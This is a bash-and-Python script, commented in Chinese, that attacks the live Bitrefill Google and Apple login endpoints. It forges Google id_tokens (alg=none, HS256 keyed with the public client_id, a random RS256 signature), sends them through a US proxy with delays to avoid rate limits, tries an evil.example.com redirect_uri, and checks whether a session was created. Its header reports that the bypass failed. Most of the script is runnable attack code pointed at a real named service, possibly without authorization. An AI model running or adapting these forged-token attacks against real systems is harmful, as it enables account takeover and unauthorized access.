#!/usr/bin/env bash
# Bitrefill 身份断言登录端点（Google id_token / Apple access_code）入参校验与错误分支探测
# 结论：全部畸形断言落同一未捕获异常 500（21B），外部无法推进到「验签通过」分支 —— 不可绕过。
# 前置：US 出口 + >=13s/发 + curl --noproxy '*' 直连。详见 usage。
set -u
B=${B:-https://www.bitrefill.com}
API=${API:-https://api.bitrefill.com}
PX=${PX:-}                 # 例 http://<REDACTED>@us.<exit>:3010 ；留空=直连
UA=${UA:-"Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36"}
DELAY=${DELAY:-13}
TMP=$(mktemp -d)

C=(curl -sS -m 25 -o "$TMP/body" -D "$TMP/hdr" -w '%{http_code}')
[ -n "$PX" ] && C=(curl -sS -m 25 -x "$PX" -o "$TMP/body" -D "$TMP/hdr" -w '%{http_code}')

req() { # req <label> <url> <json-body>
  local label=$1 url=$2 body=$3 code len etag ck sha
  code=$("${C[@]}" -X POST "$url" \
      -H 'Content-Type: application/json' \
      -H 'Accept: application/json' \
      -H 'Origin: https://www.bitrefill.com' \
      -H 'Referer: https://www.bitrefill.com/login' \
      -A "$UA" --data-binary "$body")
  len=$(wc -c < "$TMP/body")
  etag=$(tr -d '\r' < "$TMP/hdr" | awk 'tolower($1)=="etag:"{print $2}')
  ck=$(tr -d '\r' < "$TMP/hdr" | grep -ci '^set-cookie:' || true)
  sha=$(sha256sum "$TMP/body" | cut -c1-16)
  printf '%-28s %s  LEN=%-4s etag=%-42s SetCookie=%s sha256[:16]=%s\n' \
         "$label" "$code" "$len" "${etag:-<none>}" "$ck" "$sha"
  echo "--- body ---"; head -c 120 "$TMP/body"; echo; echo
  sleep "$DELAY"
}

# 0) 出口自检（必须 loc=US）
echo "[0] exit self-check:"; curl -sS ${PX:+-x "$PX"} -A "$UA" "$B/cdn-cgi/trace" | grep -E '^(ip|loc|colo)='; echo

# 1) 造断言素材：从零鉴权辅助端点拿真实 client_id / oauth_state（伪造 aud/iss 的准确来源）
echo "[1] client_id / oauth_state:"
curl -sS ${PX:+-x "$PX"} -A "$UA" "$B/api/accounts/auth/login/google/client_id"; echo
curl -sS ${PX:+-x "$PX"} -A "$UA" "$B/api/accounts/auth/login/google/oauth_state"; echo

# 2) 基线判门型：google 空 body vs apple 空值
req 'google body={}'                  "$B/api/accounts/auth/login/google" '{}'
req 'apple access_code=""'            "$B/api/accounts/auth/login/apple"  '{"access_code":"","redirect_uri":"https://www.bitrefill.com/login/callback"}'

# 3) 构造 JWT 矩阵（alg=none / HS256 用 client_id 当密钥 / RS256 随机签 / 纯垃圾）
CID=${CID:-"<google client_id from step 1>"}
python3 - "$CID" "$TMP" <<'PY'
import sys, json, base64, hmac, hashlib, os, time, secrets
cid, tmp = sys.argv[1], sys.argv[2]
b64u = lambda b: base64.urlsafe_b64encode(b).rstrip(b'=').decode()
now = int(time.time())
payload = {"iss":"https://accounts.google.com","azp":cid,"aud":cid,
           "sub":secrets.token_hex(12),"email":"probe@example.invalid","email_verified":True,
           "iat":now-30,"exp":now+3300}
p = b64u(json.dumps(payload,separators=(',',':')).encode())
head = b64u(json.dumps({"alg":"none","typ":"JWT"},separators=(',',':')).encode())
none_tok = head + "." + p + "."
open(f"{tmp}/jwt_none.txt","w").write(none_tok)
sig = hmac.new(cid.encode(), none_tok.rsplit('.',1)[0].encode(), hashlib.sha256).digest()
open(f"{tmp}/jwt_hs.txt","w").write(none_tok.rsplit('.',1)[0] + "." + b64u(sig))
open(f"{tmp}/jwt_rs.txt","w").write(none_tok.rsplit('.',1)[0] + "." + b64u(os.urandom(256)))
print("jwt written:", "none", "hs256(client_id)", "rs256(random)")
PY

# 4) 矩阵正打
req 'google alg=none'    "$B/api/accounts/auth/login/google" "{\"token\":\"$(cat "$TMP/jwt_none.txt")\"}"
req 'google HS256(cid)'  "$B/api/accounts/auth/login/google" "{\"token\":\"$(cat "$TMP/jwt_hs.txt")\"}"
req 'google HS256(cid)'  "$API/v1/rebeca/auth/login/google"  "{\"token\":\"$(cat "$TMP/jwt_hs.txt")\"}"
req 'google garbage'     "$API/v1/rebeca/auth/login/google"  '{"token":"not.a.jwt"}'
req 'google body={}'     "$API/v1/rebeca/auth/login/google"  '{}'

# 5) apple：随机非空 access_code + 两个 redirect_uri（正/邪）逐字节对比
AC=$(python3 -c 'import secrets,base64;print(base64.urlsafe_b64encode(secrets.token_bytes(32)).decode())')
req 'apple rand + legit ruri' "$B/api/accounts/auth/login/apple" "{\"access_code\":\"$AC\",\"redirect_uri\":\"https://www.bitrefill.com/login/callback\"}"
req 'apple rand + evil  ruri' "$B/api/accounts/auth/login/apple" "{\"access_code\":\"$AC\",\"redirect_uri\":\"https://evil.example.com/cb\"}"

# 6) 是否铸出会话：无 Cookie 回打账号端点（必须真 GET，POST 会得到 404/405 掩盖判据）
echo "[6] session check: GET /api/accounts/account (no cookie)"
curl -sS -m 25 ${PX:+-x "$PX"} -A "$UA" -H 'Accept: application/json' \
     -w '\n[status=%{http_code} len=%{size_download}]\n' \
     "$B/api/accounts/account"
sleep "$DELAY"

echo "[*] 离线自证 etag（把 observed 换成上面打印的值）："
python3 - <<'PY'
import hashlib, base64
for s in (b"Internal Server Error", b"Bad Request"):
    print(len(s), "0x%x" % len(s), base64.b64encode(hashlib.sha1(s).digest()).decode())
# 期望：21 0x15 -> /6VXivhc2MKdLfIkLcUE47K6aH0   => etag W/"15-/6VXivhc2MKdLfIkLcUE47K6aH0"
#       11 0xb  -> EFiDB1U+dmqzx9Mo2UjcZ1SJPO8   => etag W/"b-EFiDB1U+dmqzx9Mo2UjcZ1SJPO8"
PY
rm -rf "$TMP"